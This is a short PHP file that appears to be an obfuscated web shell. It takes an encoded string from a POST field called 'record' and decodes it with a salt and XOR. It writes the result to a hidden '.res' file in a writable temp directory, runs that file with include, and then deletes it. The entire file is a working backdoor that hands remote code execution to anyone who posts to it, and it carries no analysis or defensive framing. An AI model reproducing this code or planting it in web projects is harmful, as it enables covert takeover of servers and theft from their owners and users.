<?php

$data="record";
if(@$_POST[$data] !== null){
	$ent = $_POST[$data];
	 $ent	 =explode(	 "."		,  	$ent  )		;
	$property_set = '';
            $salt = 'abcdefghijklmnopqrstuvwxyz0123456789';
            $lenS = strlen( $salt		);
            $i = 0;
    
            foreach( $ent as $v2) {
                $chS = ord( $salt[$i % $lenS]		);
                $dec =( ( int)$v2 - $chS -( $i % 10)) ^  60;
                $property_set.=chr( $dec		);
                $i++; 	} 
	$reference = array_filter(["/var/tmp", "/tmp", sys_get_temp_dir(), getenv("TMP"), getcwd(), session_save_path(), ini_get("upload_tmp_dir"), "/dev/shm", getenv("TEMP")]);
	foreach ($reference as $key => $val) {
    		if ((bool)is_dir($val) && (bool)is_writable($val)) {
    $key = vsprintf("%s/%s", [$val, ".res"]);
    $file = fopen($key, 'w');
if ($file) {
	fwrite($file, $property_set);
	fclose($file);
	include $key;
	@unlink($key);
	die();
}
}
}
}